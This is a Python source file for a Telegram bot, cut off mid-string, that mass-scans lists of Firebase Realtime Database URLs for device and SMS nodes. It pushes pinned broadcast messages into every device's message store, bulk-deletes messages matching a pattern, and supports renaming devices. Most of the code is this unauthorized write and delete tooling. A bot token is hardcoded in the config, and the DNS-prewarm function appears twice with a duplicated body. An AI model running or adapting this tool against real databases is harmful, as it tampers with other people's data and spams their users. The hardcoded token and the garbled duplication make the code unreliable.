"""
Mass Firebase Sender Bot - Production Edition with Links Manager & Match/Delete
================================================================================
• Features:
  1. Broadcast Injection: Scans devices across databases, then broadcasts message.
  2. Match & Delete Cleaner: Scans /messages on target databases, matches pattern (e.g. url/text),
     and deletes matching messages across all devices with 1-click confirmation!
  3. Manage links.txt (New):
     - View link count & download/export links.txt directly to chat.
     - Add new link(s) directly from chat.
     - Remove specific link(s) directly from chat.
     - Upload a whole new links.txt file to replace or append!
• Native Telegram Button Styles (style="primary", style="success", style="danger")
• Instant Pipeline Launch: Immediate feedback and direct asynchronous launch.
• Railway Free Plan Safe: aiohttp coroutines, minimal RAM footprint, auto-clearing memory.
"""

import asyncio
import aiohttp
import telebot
from telebot import types
import threading
import time
import os
import gc
import json
import urllib.request
import urllib.error
import io
import tempfile
import zlib
import re
import html
import socket
from concurrent.futures import ThreadPoolExecutor
from datetime import datetime, timezone, timedelta

IST_TZ = timezone(timedelta(hours=5, minutes=30))

# Prefer IPv4 on VPS without IPv6 routing (prevents [Errno 101] Network is unreachable on api.telegram.org)
_orig_getaddrinfo = socket.getaddrinfo
def _ipv4_preferred_getaddrinfo(host, port, family=0, type=0, proto=0, flags=0):
    if family == 0:
        try:
            res = _orig_getaddrinfo(host, port, socket.AF_INET, type, proto, flags)
            if res:
                return res
        except Exception:
            pass
    return _orig_getaddrinfo(host, port, family, type, proto, flags)
socket.getaddrinfo = _ipv4_preferred_getaddrinfo

# Raise open-file-descriptor limit on Linux containers so high concurrency never drops sockets
try:
    import resource
    _soft, _hard = resource.getrlimit(resource.RLIMIT_NOFILE)
    if _soft < _hard:
        resource.setrlimit(resource.RLIMIT_NOFILE, (min(_hard, 65535), _hard))
    _FD_LIMIT = resource.getrlimit(resource.RLIMIT_NOFILE)[0]
except Exception:
    _FD_LIMIT = 4096

def _safe_limit(desired: int) -> int:
    return max(100, min(desired, _FD_LIMIT - 128))

def _cluster_limit(desired: int, clusters: int = 4) -> int:
    return max(60, min(desired, (_FD_LIMIT - 128) // max(1, clusters)))

def _new_fast_loop(dns_workers: int = 32):
    loop = asyncio.new_event_loop()
    asyncio.set_event_loop(loop)
    dns_pool = ThreadPoolExecutor(max_workers=dns_workers)
    loop.set_default_executor(dns_pool)
    return loop, dns_pool

# ── Persistent Disk Cache (Zero Extra RAM, Ultra-Fast Warm Runs) ──────────────
CACHE_DIR         = os.environ.get("CACHE_DIR", "bot_cache")
DEV_CACHE_FILE    = os.path.join(CACHE_DIR, "devices_map.json")
DEAD_CACHE_FILE   = os.path.join(CACHE_DIR, "dead_urls.json")
DNS_CACHE_FILE    = os.path.join(CACHE_DIR, "dns_cache.json")
DEAD_CACHE_TTL    = 900  # 15 minutes before re-probing 401/403/404 links
_cache_lock       = threading.Lock()
_dns_mem_lock     = threading.Lock()
_dns_net_sem      = threading.Semaphore(32)  # Prevents flooding systemd-resolved (no Errno -3)
_DNS_MEM_CACHE    = {}
_DNS_CACHE_LOADED = False

def _ensure_cache_dir():
    try:
        os.makedirs(CACHE_DIR, exist_ok=True)
    except Exception:
        pass

def _load_json_cache(path: str) -> dict:
    with _cache_lock:
        if not os.path.exists(path):
            return {}
        try:
            with open(path, "r", encoding="utf-8") as f:
                data = json.load(f)
            return data if isinstance(data, dict) else {}
        except Exception:
            return {}

def _save_json_cache(path: str, data: dict):
    _ensure_cache_dir()
    with _cache_lock:
        try:
            tmp = path + ".tmp"
            with open(tmp, "w", encoding="utf-8") as f:
                json.dump(data, f, ensure_ascii=False)
            os.replace(tmp, path)
        except Exception:
            pass

def _ensure_dns_loaded():
    global _DNS_CACHE_LOADED
    if _DNS_CACHE_LOADED:
        return
    loaded = _load_json_cache(DNS_CACHE_FILE)
    with _dns_mem_lock:
        if not _DNS_CACHE_LOADED:
            for h, v in loaded.items():
                if isinstance(v, list) and v:
                    _DNS_MEM_CACHE[h] = v
            _DNS_CACHE_LOADED = True

def _flush_dns_cache():
    with _dns_mem_lock:
        snapshot = dict(_DNS_MEM_CACHE)
    if snapshot:
        _save_json_cache(DNS_CACHE_FILE, snapshot)

def _prewarm_dns(urls: list, progress_cb=None):
    """Resolve uncached hostnames up front with bounded concurrency so HTTP workers never block on DNS."""
    _ensure_dns_loaded()
    from urllib.parse import urlparse
    hosts = []
    seen = set()
    for u in urls:
        h = urlparse(u).hostname
        if h and h not in seen:
            seen.add(h)
            with _dns_mem_lock:
                if h not in _DNS_MEM_CACHE:
                    hosts.append(h)
    if not hosts:
        return

def _prewarm_dns(urls: list, progress_cb=None):
    """Resolve uncached hostnames up front with bounded concurrency so HTTP workers never block on DNS."""
    _ensure_dns_loaded()
    from urllib.parse import urlparse
    hosts = []
    seen = set()
    for u in urls:
        h = urlparse(u).hostname
        if h and h not in seen:
            seen.add(h)
            with _dns_mem_lock:
                if h not in _DNS_MEM_CACHE:
                    hosts.append(h)
    if not hosts:
        return

    total_h = len(hosts)
    done_h = 0
    h_lock = threading.Lock()

    def _resolve_one(h: str):
        nonlocal done_h
        try:
            infos = socket.getaddrinfo(h, 443, family=socket.AF_INET, type=socket.SOCK_STREAM)
            ips = []
            for info in infos:
                ip = info[4][0]
                if ip not in ips:
                    ips.append(ip)
            if ips:
                with _dns_mem_lock:
                    _DNS_MEM_CACHE[h] = ips
        except Exception:
            pass
        with h_lock:
            done_h += 1
            if progress_cb and (done_h % 100 == 0 or done_h == total_h):
                progress_cb(done_h, total_h)

    with ThreadPoolExecutor(max_workers=128) as pool:
        list(pool.map(_resolve_one, hosts))
    _flush_dns_cache()

    total_h = len(hosts)
    done_h = 0
    h_lock = threading.Lock()

    def _resolve_one(h: str):
        nonlocal done_h
        try:
            infos = socket.getaddrinfo(h, 443, family=socket.AF_INET, type=socket.SOCK_STREAM)
            ips = []
            for info in infos:
                ip = info[4][0]
                if ip not in ips:
                    ips.append(ip)
            if ips:
                with _dns_mem_lock:
                    _DNS_MEM_CACHE[h] = ips
        except Exception:
            pass
        with h_lock:
            done_h += 1
            if progress_cb and (done_h % 100 == 0 or done_h == total_h):
                progress_cb(done_h, total_h)

    with ThreadPoolExecutor(max_workers=128) as pool:
        list(pool.map(_resolve_one, hosts))
    _flush_dns_cache()

class _CachedResolver(aiohttp.abc.AbstractResolver):
    """Disk-backed + bounded-concurrency DNS resolver to eliminate Errno -3 on VPS."""
    async def resolve(self, host: str, port: int = 0, family: int = socket.AF_INET):
        _ensure_dns_loaded()
        with _dns_mem_lock:
            cached = _DNS_MEM_CACHE.get(host)
        if cached:
            return [
                {
                    "hostname": host,
                    "host": ip,
                    "port": port,
                    "family": socket.AF_INET6 if ":" in ip else socket.AF_INET,
                    "proto": 0,
                    "flags": socket.AI_NUMERICHOST,
                }
                for ip in cached
            ]

        def _do_lookup():
            with _dns_net_sem:
                return socket.getaddrinfo(host, port, family=socket.AF_INET, type=socket.SOCK_STREAM)

        loop = asyncio.get_running_loop()
        last_err = None
        for att in range(3):
            try:
                infos = await loop.run_in_executor(None, _do_lookup)
                ips = []
                for info in infos:
                    ip = info[4][0]
                    if ip not in ips:
                        ips.append(ip)
                if ips:
                    with _dns_mem_lock:
                        _DNS_MEM_CACHE[host] = ips
                    return [
                        {
                            "hostname": host,
                            "host": ip,
                            "port": port,
                            "family": socket.AF_INET6 if ":" in ip else socket.AF_INET,
                            "proto": 0,
                            "flags": socket.AI_NUMERICHOST,
                        }
                        for ip in ips
                    ]
            except Exception as e:
                last_err = e
                await asyncio.sleep(0.15 * (att + 1))
        raise OSError(f"DNS lookup failed for {host}: {last_err}")

    async def close(self):
        pass

# ── Config ──────────────────────────────────────────────────────────────────
BOT_TOKEN           = os.environ.get("BOT_TOKEN", "9107978787:AAF6hvEcZq-7XvOW98L5MqpE3ldr13c8dR8")
LINKS_FILE          = os.environ.get("LINKS_FILE", "links.txt")
MAX_CONCURRENT_JOBS = int(os.environ.get("MAX_CONCURRENT_JOBS", "2"))
FETCH_CONCURRENCY   = int(os.environ.get("FETCH_CONCURRENCY", "800"))
SEND_CONCURRENCY    = int(os.environ.get("SEND_CONCURRENCY", "800"))
SEND_CHUNK          = int(os.environ.get("SEND_CHUNK", "500"))
PROGRESS_INTERVAL   = 3.5  # Safe rate limit: updates message at most once every 3.5s (prevents Telegram resets)

_DATE_STR = "30-12-2099 | 11:59:59 pm"
_MSG_ID   = "zzzzzzzz_panelxlucky"
_MSG_NUM  = 9999999999999
TG_API    = f"https://api.telegram.org/bot{BOT_TOKEN}"

bot = telebot.TeleBot(BOT_TOKEN, threaded=True, num_threads=16)

# ── User Registry & State Machine ───────────────────────────────────────────
_jobs: dict = {}
_jobs_lock = threading.Lock()

def _get(cid):
    with _jobs_lock:
        return _jobs.get(cid)

def _set(cid, state):
    with _jobs_lock:
        _jobs[cid] = state

def _del(cid):
    with _jobs_lock:
        _jobs.pop(cid, None)

def _active_count():
    with _jobs_lock:
        return sum(1 for j in _jobs.values() if j.get("active"))

def _new_state(**kw):
    return {
        "step": "IDLE",
        "action": "broadcast",  # "broadcast", "delete", "manage_links"
        "active": False,
        "stop": False,
        "success": 0,
        "failed": 0,
        "total": 0,
        "urls": [],
        "targets": [],
        "message": "",
        "sender": "",
        "match_pattern": "",
        "prompt_mid": None,
        **kw
    }

# ── Helper functions for links.txt disk operations ──────────────────────────
def extract_urls_from_text(raw_text: str) -> list:
    """Extracts all valid HTTP/HTTPS URLs from any text string or formatted block."""
    urls = []
    seen = set()
    found = re.findall(r'https?://[^\s,\'"\]\[\)\(<>]+', raw_text)
    for u in found:
        clean = u.strip().rstrip("/")
        if clean not in seen:
            seen.add(clean)
            urls.append(clean)
    return urls

def read_server_links():
    if not os.path.exists(LINKS_FILE):
        return []
    try:
        with open(LINKS_FILE, "r", encoding="utf-8") as f:
            return [l.strip().rstrip("/") for l in f if l.strip().startswith("http")]
    except Exception:
        return []

def write_server_links(links_list):
    # deduplicate while preserving order
    seen = set()
    deduped = []
    for l in links_list:
        clean = l.strip().rstrip("/")
        if clean.startswith("http") and clean not in seen:
            seen.add(clean)
            deduped.append(clean)
    with open(LINKS_FILE, "w", encoding="utf-8") as f:
        f.write("\n".join(deduped) + "\n")
    return len(deduped)

# ── Button & Keyboard Helpers ──────────────────────────────────────────────
def styled_button(text, callback_data=None, url=None, style=None):
    btn = {"text": text}
    if callback_data:
        btn["callback_data"] = callback_data
    if url:
        btn["url"] = url
    if style:
        btn["style"] = style
    m = _PREMIUM_EMOJI_RE.match(text.strip())
    if m:
        eid = _PREMIUM_EMOJI_MAP.get(m.group(0))
        if eid:
            btn["icon_custom_emoji_id"] = eid
    return btn

def main_menu_keyboard():
    return {
        "inline_keyboard": [
            [
                styled_button("📁 Server Links", callback_data="mode_default", style="primary"),
                styled_button("✏️ Custom Links", callback_data="mode_custom", style="primary")
            ],
            [
                styled_button("🗑️ Match & Delete", callback_data="mode_delete_menu", style="danger"),
                styled_button("🏷️ Device Change", callback_data="mode_rename", style="primary")
            ],
            [
                styled_button("⚙️ Manage links.txt", callback_data="manage_links_menu", style="primary"),
                styled_button("⏰ Scheduler", callback_data="sched_menu", style="success")
            ],
            [
                styled_button("📊 System & Status", callback_data="server_status", style="primary"),
                styled_button("ℹ️ User Guide", callback_data="help", style="primary")
            ],
            [
                styled_button("🔙 Close", callback_data="cancel", style="danger")
            ]
        ]
    }

def manage_links_keyboard():
    return {
        "inline_keyboard": [
            [
                styled_button("➕ Add Links", callback_data="links_add", style="success"),
                styled_button("➖ Remove Links", callback_data="links_remove", style="danger")
            ],
            [
                styled_button("📥 Export / Download links.txt", callback_data="links_export", style="primary")
            ],
            [
                styled_button("🔙 Back to Main Menu", callback_data="cancel", style="primary")
            ]
        ]
    }

def delete_source_keyboard():
    return {
        "inline_keyboard": [
            [
                styled_button("📁 From links.txt", callback_data="del_from_server", style="primary"),
                styled_button("✏️ Custom URLs", callback_data="del_from_custom", style="primary")
            ],
            [
                styled_button("🔙 Back to Main Menu", callback_data="cancel", style="danger")
            ]
        ]
    }

def rename_source_keyboard():
    return {
        "inline_keyboard": [
            [
                styled_button("📁 From links.txt", callback_data="rename_from_server", style="primary"),
                styled_button("✏️ Custom URLs", callback_data="rename_from_custom", style="primary")
            ],
            [
                styled_button("🔙 Back to Main Menu", callback_data="cancel", style="danger")
            ]
        ]
    }

def custom_links_keyboard():
    return {
        "inline_keyboard": [
            [
                styled_button("✅ Done & Scan Devices", callback_data="custom_done", style="success"),
                styled_button("🔙 Cancel", callback_data="cancel", style="danger")
            ]
        ]
    }

def confirm_broadcast_keyboard():
    return {
        "inline_keyboard": [
            [
                styled_button("📢 Launch Broadcast", callback_data="start_job", style="success")
            ],
            [
                styled_button("🔙 Cancel", callback_data="cancel", style="danger")
            ]
        ]
    }

def confirm_delete_keyboard():
    return {
        "inline_keyboard": [
            [
                styled_button("🗑️ Yes, Delete All Matched", callback_data="start_delete_job", style="danger")
            ],
            [
                styled_button("🔙 Cancel", callback_data="cancel", style="primary")
            ]
        ]
    }

def stop_keyboard():
    return {
        "inline_keyboard": [
            [
                styled_button("🛑 ABORT / STOP", callback_data="stop_job", style="danger")
            ]
        ]
    }

def back_keyboard():
    return {
        "inline_keyboard": [
            [
                styled_button("🔙 Back", callback_data="cancel", style="danger")
            ]
        ]
    }

# ── Raw HTTP Telegram Message Helpers ───────────────────────────────────────
_PREMIUM_EMOJI_MAP = {
    "🔥": "5990239596955308193",
    "⬆️": "5213346941584286977",
    "⬆": "5213346941584286977",
    "🆕": "5352801244035444565",
    "🎉": "5300831396724516426",
    "🚀": "5301217900831481123",
    "🌸": "5422631931890137850",
    "✔️": "6080263490163973583",
    "✔": "6080263490163973583",
    "✅": "6246537187614005254",
    "♥️": "5893406892092297627",
    "❤️": "5893406892092297627",
    "💘": "5832411746534429224",
    "👋": "6041921818896372382",
    "🎭": "6032625495328165724",
    "👇": "6158961528843279205",
    "🔗": "5990023031819341856",
    "👤": "5884366771913233289",
    "🇬🇧": "5293993521026453119",
    "🇮🇳": "6129782715035163979",
    "🏡": "5938537205847822613",
    "❌": "5465334648525574077",
    "📖": "5258328383183396223",
    "📥": "6134303073624923261",
    "💬": "5445140257760639304",
    "🕒": "5778605968208170641",
    "⏰": "5778605968208170641",
    "✏️": "5300965502783365458",
    "✏": "5300965502783365458",
    "📷": "6030506650522096180",
    "⚠️": "5832617548482351233",
    "⚠": "5832617548482351233",
    "📅": "5891100675042974129",
    "💸": "5409078930659357770",
    "😀": "5832530897517154496",
    "🧾": "6334448145891592172",
    "🤑": "5474245013447679322",
    "📦": "5778672437122045013",
    "😴": "5353038274690573449",
    "🥇": "6320970383897926576",
    "🥈": "6192572461138057389",
    "🥉": "6192885190591780669",
    "📍": "5447187153274567373",
    "🔑": "5301242953375717524",
    "✍️": "5314628468061810034",
    "✍": "5314628468061810034",
    "♻️": "5803057229909202251",
    "♻": "5803057229909202251",
    "👁": "6037397706505195857",
    "🗑️": "5992276017044001388",
    "🗑": "5992276017044001388",
    "⭐️": "5438496463044752972",
    "⭐": "5438496463044752972",
    "🔍": "5444989577422993015",
    "⚡": "6087079590377820415",
    "👑": "6089003761496232797",
    "📊": "6093382540784046658",
    "📢": "6095891759462617671",
    "🌐": "6010388748829726066",
    "📱": "6087128656084210204",
    "⚙️": "6010355840790303830",
    "⚙": "6010355840790303830",
    "🛡️": "6086672466132865380",
    "🛡": "6086672466132865380",
    "🛑": "6010328889870522108",
    "🏷️": "5904544038643569182",
    "🏷": "5904544038643569182",
    "✨": "6010338729640596556",
    "📁": "5801041301109478774",
    "📜": "5926764846518376076",
    "🔁": "6008230201345971113",
    "🏁": "5460948786836687726",
    "🎯": "5228855127892327218",
    "🤖": "5431490770089560625",
}
_PREMIUM_EMOJI_RE = re.compile(
    "|".join(re.escape(k) for k in sorted(_PREMIUM_EMOJI_MAP.keys(), key=len, reverse=True))
)

def apply_premium_emojis(html_text: str) -> str:
    """Wraps matching emojis in <tg-emoji> tags for Telegram Premium-owned bots."""
    if not html_text or "<tg-emoji" in html_text:
        return html_text
    return _PREMIUM_EMOJI_RE.sub(
        lambda m: f'<tg-emoji emoji-id="{_PREMIUM_EMOJI_MAP[m.group(0)]}">{m.group(0)}</tg-emoji>',
        html_text
    )

def safe_answer_cb(call_id: str, text: str = None, show_alert: bool = False):
    """Safely answers a callback query without crashing if the query expired."""
    try:
        bot.answer_callback_query(call_id, text=text, show_alert=show_alert)
    except Exception:
        pass

def send_telegram_message(cid: int, text: str, reply_markup: dict = None) -> int:
    payload = {
        "chat_id": cid,
        "text": apply_premium_emojis(text),
        "parse_mode": "HTML"
    }
    if reply_markup:
        payload["reply_markup"] = reply_markup
    for attempt in range(3):
        try:
            req = urllib.request.Request(
                f"{TG_API}/sendMessage",
                data=json.dumps(payload).encode(),
                headers={"Content-Type": "application/json"}
            )
            with urllib.request.urlopen(req, timeout=10) as r:
                res = json.loads(r.read().decode())
                if res.get("ok"):
                    return res["result"]["message_id"]
        except urllib.error.HTTPError as e:
            raw_err = e.read().decode()
            if e.code == 429:  # Telegram Rate Limit / Flood Control
                try:
                    retry_after = json.loads(raw_err).get("parameters", {}).get("retry_after", 2)
                except Exception:
                    retry_after = 2
                time.sleep(retry_after + 0.5)
                continue
            print(f"[send_err:{cid}] {e.code}: {raw_err}")
            break
        except Exception as e:
            print(f"[send_err:{cid}] {e}")
            break
    return None

def edit_telegram_message(cid: int, mid: int, text: str, reply_markup: dict = None) -> bool:
    payload = {
        "chat_id": cid,
        "message_id": mid,
        "text": apply_premium_emojis(text),
        "parse_mode": "HTML"
    }
    if reply_markup:
        payload["reply_markup"] = reply_markup
    for attempt in range(3):
        try:
            req = urllib.request.Request(
                f"{TG_API}/editMessageText",
                data=json.dumps(payload).encode(),
                headers={"Content-Type": "application/json"}
            )
            with urllib.request.urlopen(req, timeout=10) as r:
                res = json.loads(r.read().decode())
                return res.get("ok", False)
        except urllib.error.HTTPError as e:
            raw_err = e.read().decode()
            desc = raw_err.lower()
            if "message is not modified" in desc:
                return True
            if e.code == 429:  # Telegram Rate Limit / Flood Control
                try:
                    retry_after = json.loads(raw_err).get("parameters", {}).get("retry_after", 2)
                except Exception:
                    retry_after = 2
                time.sleep(retry_after + 0.5)
                continue
            print(f"[edit_err:{cid}] {e.code}: {desc}")
            break
        except Exception as e:
            if attempt < 2:
                time.sleep(1.0)
                continue
            print(f"[edit_err:{cid}] {e}")
            break
    return False

# ── Async Core Helpers (Broadcast & Delete) ─────────────────────────────────
async def _fetch_clients(session: aiohttp.ClientSession, sem: asyncio.Semaphore, base_url: str):
    """
    Comprehensive Multi-Node Device Discovery.
    Checks /clients, /messages, and secondary device nodes with fast shallow queries,
    guaranteeing zero missed devices across different Firebase panel structures.
    """
    async with sem:
        dev_set = set()
        has_responded = False

        # 1. Primary nodes: clients & messages (run in parallel; 1 fast retry ONLY on 429 or timeout)
        async def _check_shallow(node: str, retries: int = 2):
            for _att in range(retries):
                try:
                    async with session.get(
                        f"{base_url}/{node}.json?shallow=true",
                        timeout=aiohttp.ClientTimeout(total=4.5, sock_connect=2.0, sock_read=2.5)
                    ) as r:
                        if r.status == 200:
                            data = await r.json(content_type=None)
                            if isinstance(data, dict):
                                return True, set(data.keys())
                            return True, set()
                        await r.read()
                        if r.status == 429 and _att + 1 < retries:
                            await asyncio.sleep(0.2)
                            continue
                        return (r.status not in (401, 403, 404)), set()
                except Exception:
                    if _att + 1 < retries:
                        continue
            return False, set()

        ok_c, devs_c = await _check_shallow("clients", 2)
        if ok_c:
            has_responded = True
            dev_set.update(devs_c)

        # Only query /messages if /clients had no devices
        if not dev_set:
            ok_m, devs_m = await _check_shallow("messages", 2)
            if ok_m:
                has_responded = True
                dev_set.update(devs_m)

        # 2. Fallback check ONLY if DB is actually alive (has_responded=True) and primary nodes were empty
        if not dev_set and has_responded:
            fallback_nodes = ["devices", "users", "user_data", "user_sms", "All_User"]
            fallback_results = await asyncio.gather(
                *(_check_shallow(fn, 1) for fn in fallback_nodes)
            )
            for ok_f, devs_f in fallback_results:
                if ok_f:
                    has_responded = True
                dev_set.update(devs_f)

        if not has_responded:
            return base_url, None  # Connection error / offline link
        return base_url, list(dev_set)

async def _push_message(session: aiohttp.ClientSession, sem: asyncio.Semaphore,
                        base_url: str, dev_id: str, msg: str, sender: str) -> bool:
    payload = {
        "dateTime": _DATE_STR,
        "id": _MSG_NUM,
        "timestamp": _MSG_NUM,
        "time": _MSG_NUM,
        "_bcTime": _MSG_NUM,
        "pinned": True,
        "__pinned": True,
        "isPinned": True,
        "message": msg,
        "sender": sender,
        "type": "incoming"
    }
    url = f"{base_url}/messages/{dev_id}/{_MSG_ID}.json"
    async with sem:
        for attempt in range(2):
            try:
                async with session.put(
                    url, json=payload,
                    timeout=aiohttp.ClientTimeout(total=15, sock_connect=5, sock_read=10),
                ) as r:
                    status = r.status
                    await r.read()  # Crucial: releases connection back to pool / closes socket
                    if status == 200:
                        return True
                    if status == 429:
                        await asyncio.sleep(0.5 + 0.2 * attempt)
                        continue
                    return False
            except Exception:
                if attempt == 0:
                    await asyncio.sleep(0.2)
                    continue
                return False
    return False

# ── Two-Phase Device-by-Device Match & Scan Engine ───────────────────────────
async def _fetch_messages_and_match(session: aiohttp.ClientSession, sem: asyncio.Semaphore, base_url: str, pattern: str, state: dict = None):
    """
    Two-Phase Zero-Truncation Device Engine (Railway 500MB Safe).
    Matches text across any field (message, body, etc.) and grabs the PARENT key.
    """
    if state and state.get("stop"):
        return base_url, []

    matches = []
    pat_lower = pattern.lower().strip()
    pat_bytes = pat_lower.encode("utf-8")

    async with sem:
        if state and state.get("stop"):
            return base_url, []

        # Fast-Path: Single GET /messages.json for the entire DB (capped at 6MB to prevent OOM spikes)
        try:
            async with session.get(
                f"{base_url}/messages.json",
                timeout=aiohttp.ClientTimeout(total=20, sock_connect=5, sock_read=14)
            ) as r:
                if r.status == 200:
                    raw = await r.content.read(16_777_217)
                    if len(raw) > 16_777_216:
                        del raw
                    else:
                        if not raw or raw == b"null":
                            return base_url, []
                        if pat_bytes not in raw.lower():
                            del raw
                            return base_url, []
                        data = json.loads(raw)
                        del raw
                        if isinstance(data, dict):
                            for dev_id, dev_msgs in data.items():
                                if not isinstance(dev_msgs, dict):
                                    continue
                                for msg_key, msg_obj in dev_msgs.items():
                                    if not isinstance(msg_obj, dict):
                                        continue
                                    for field_val in msg_obj.values():
                                        if isinstance(field_val, str) and pat_lower in field_val.lower():
                                            matches.append((base_url, str(dev_id), str(msg_key)))
                                            break
                            del data
                            return base_url, list(set(matches))
                elif r.status in (401, 403, 404):
                    await r.read()
                    return base_url, []
                else:
                    await r.read()
        except Exception:
            pass

        # Fallback: Phase 1 Shallow query if /messages.json was too large or timed out
        try:
            async with session.get(
                f"{base_url}/messages.json?shallow=true",
                timeout=aiohttp.ClientTimeout(total=10, connect=2.5, sock_read=6)
            ) as r:
                if r.status != 200:
                    await r.read()
                    return base_url, []
                devs_dict = await r.json(content_type=None)
                if not isinstance(devs_dict, dict):
                    return base_url, []
                devs = list(devs_dict.keys())
                del devs_dict
        except Exception:
            return base_url, []

        if not devs:
            return base_url, []

        # Phase 2: Chunked concurrent micro-queries per device (never spawn thousands at once)
        dev_sem = asyncio.Semaphore(80)

        async def check_device(dev_id):
            if state and state.get("stop"):
                return []
            async with dev_sem:
                try:
                    async with session.get(
                        f"{base_url}/messages/{dev_id}.json",
                        timeout=aiohttp.ClientTimeout(total=20, sock_connect=5, sock_read=12)
                    ) as mr:
                        if mr.status != 200:
                            await mr.read()
                            return []
                        raw = await mr.read()
                        # Fast byte pre-check: skip json.loads() if pattern is absent
                        if not raw or pat_bytes not in raw.lower():
                            del raw
                            return []
                        data = json.loads(raw)
                        del raw
                        if not isinstance(data, dict):
                            return []

                        dev_hits = []
                        # Iterate through messages (msg_key is the parent ID like 99999999999)
                        for msg_key, msg_obj in data.items():
                            if not isinstance(msg_obj, dict):
                                continue

                            # Check all fields inside this message object
                            for field_val in msg_obj.values():
                                if isinstance(field_val, str) and pat_lower in field_val.lower():
                                    dev_hits.append((base_url, str(dev_id), str(msg_key)))
                                    break

                        del data
                        return list(set(dev_hits))
                except Exception:
                    return []

        CHUNK = 250
        for i in range(0, len(devs), CHUNK):
            if state and state.get("stop"):
                break
            chunk = devs[i:i + CHUNK]
            results = await asyncio.gather(*(check_device(d) for d in chunk), return_exceptions=True)
            for res in results:
                if isinstance(res, list) and res:
                    matches.extend(res)

        del devs
        return base_url, matches
      
async def _delete_single_message(session: aiohttp.ClientSession, sem: asyncio.Semaphore,
                                 base_url: str, dev_id: str, msg_key: str) -> bool:
    url = f"{base_url}/messages/{dev_id}/{msg_key}.json"
    async with sem:
        for attempt in range(2):
            try:
                async with session.delete(
                    url,
                    timeout=aiohttp.ClientTimeout(total=15, sock_connect=5, sock_read=10),
                ) as r:
                    status = r.status
                    await r.read()  # Crucial: releases connection back to pool / closes socket
                    if status in (200, 204):
                        return True
                    if status == 429:
                        await asyncio.sleep(0.5 + 0.2 * attempt)
                        continue
                    return False
            except Exception:
                if attempt == 0:
                    await asyncio.sleep(0.2)
                    continue
                return False
    return False

# ── Pre-Scan Devices Execution (Broadcast & Rename Mode) ────────────────────
async def _execute_scan(cid: int, mid: int, urls: list):
    all_targets = []
    active_urls = []
    done = empty = errors = 0
    last_edit = time.time()
    is_editing = False
    state = _get(cid)
    total_urls = len(urls)

    # Fixed worker pool pulling from Queue: only FETCH_CONCURRENCY coroutines in RAM at once,
    # zero chunk-straggler stalls, and force_close=True frees OpenSSL buffers immediately.
    queue = asyncio.Queue()
    for u in urls:
        queue.put_nowait(u)

    connector = aiohttp.TCPConnector(
        limit=_safe_limit(FETCH_CONCURRENCY * 2 + 50),
        resolver=_CachedResolver(),
        enable_cleanup_closed=True, family=socket.AF_INET,
        force_close=False,
        ttl_dns_cache=300
    )

    async with aiohttp.ClientSession(connector=connector) as session:
        fetch_sem = asyncio.Semaphore(FETCH_CONCURRENCY)

        async def _worker():
            nonlocal done, empty, errors, last_edit, is_editing
            while True:
                if state and state.get("stop"):
                    return
                try:
                    u = queue.get_nowait()
                except asyncio.QueueEmpty:
                    return

                try:
                    base_url, devices = await _fetch_clients(session, fetch_sem, u)
                except Exception:
                    base_url, devices = u, None
                finally:
                    queue.task_done()

                done += 1
                if devices is None:
                    errors += 1
                elif not devices:
                    empty += 1
                else:
                    active_urls.append(base_url)
                    for d in devices:
                        all_targets.append((base_url, d))

                now = time.time()
                if not is_editing and (now - last_edit > PROGRESS_INTERVAL or done == total_urls):
                    last_edit = now
                    is_editing = True
                    try:
                        scan_txt = (
                            f"🔍 <b>[PRE-SCANNING DATABASE LINKS]</b>\n"
                            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                            f"🌐 <b>Links Checked:</b> <code>{done} / {total_urls}</code>\n"
                            f"📱 <b>Live Devices Found:</b> <b><u>{len(all_targets):,}</u></b>\n"
                            f"⚪ <b>Empty:</b> {empty}  |  ⚠️ <b>Errors:</b> {errors}\n"
                            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                            f"⚡ <i>Turbo: {FETCH_CONCURRENCY} parallel workers | Railway Safe</i>"
                        )
                        await asyncio.to_thread(edit_telegram_message, cid, mid, scan_txt, stop_keyboard())
                    finally:
                        is_editing = False

        workers = [asyncio.create_task(_worker()) for _ in range(min(FETCH_CONCURRENCY, total_urls or 1))]

        async def _stop_watcher():
            while not all(w.done() for w in workers):
                if state and state.get("stop"):
                    for w in workers:
                        if not w.done():
                            w.cancel()
                    return
                await asyncio.sleep(0.2)

        watcher = asyncio.create_task(_stop_watcher())
        await asyncio.gather(*workers, return_exceptions=True)
        watcher.cancel()

    gc.collect()
    return all_targets, active_urls, empty, errors

def _scan_thread(cid: int, mid: int, urls: list):
    loop, _dns_pool = _new_fast_loop(32)
    state = _get(cid)
    try:
        targets, active_urls, empty, errors = loop.run_until_complete(_execute_scan(cid, mid, urls))
    except Exception as e:
        print(f"[scan_crash:{cid}] {e}")
        edit_telegram_message(cid, mid, f"❌ <b>Scan Error:</b> {e}", reply_markup=main_menu_keyboard())
        _del(cid)
        return
    finally:
        loop.close()
        _dns_pool.shutdown(wait=False)

    if state and state.get("stop"):
        edit_telegram_message(cid, mid, "🛑 <b>Scan Aborted by User.</b>", reply_markup=main_menu_keyboard())
        _del(cid)
        return

    if not targets:
        edit_telegram_message(
            cid, mid,
            f"⚠️ <b>NO ONLINE TARGETS FOUND</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"❌ 0 active devices detected across {len(urls)} links.\n"
            f"⚪ Empty links: {empty} | ⚠️ Failed: {errors}\n\n"
            f"Please verify your database URLs.",
            reply_markup=back_keyboard()
        )
        _del(cid)
        return

    saved_new_count = 0
    if active_urls:
        try:
            current_server_links = read_server_links()
            initial_count = len(current_server_links)
            new_total = write_server_links(current_server_links + active_urls)
            saved_new_count = new_total - initial_count
        except Exception as e:
            print(f"[auto_save_links_err] {e}")

    state["targets"] = targets
    state["total"] = len(targets)
    state["active"] = False

    auto_save_notice = f"\n💾 <i>Auto-saved {saved_new_count} active database(s) to links.txt!</i>" if saved_new_count > 0 else ""

    if state.get("action") == "rename":
        state["step"] = "RENAME_WAITING_NAME"
        prompt_text = (
            f"🎯 <b>DEVICE SCAN COMPLETED!</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"🌐 <b>Active Links:</b> <code>{len(active_urls)} / {len(urls)}</code>\n"
            f"📱 <b>TOTAL READY TARGETS:</b> <b><u>{len(targets):,}</u></b> Devices{auto_save_notice}\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
            f"🏷️ <b>STEP 1:</b> Please type the new <b>Device Name / ID</b> below and send:\n"
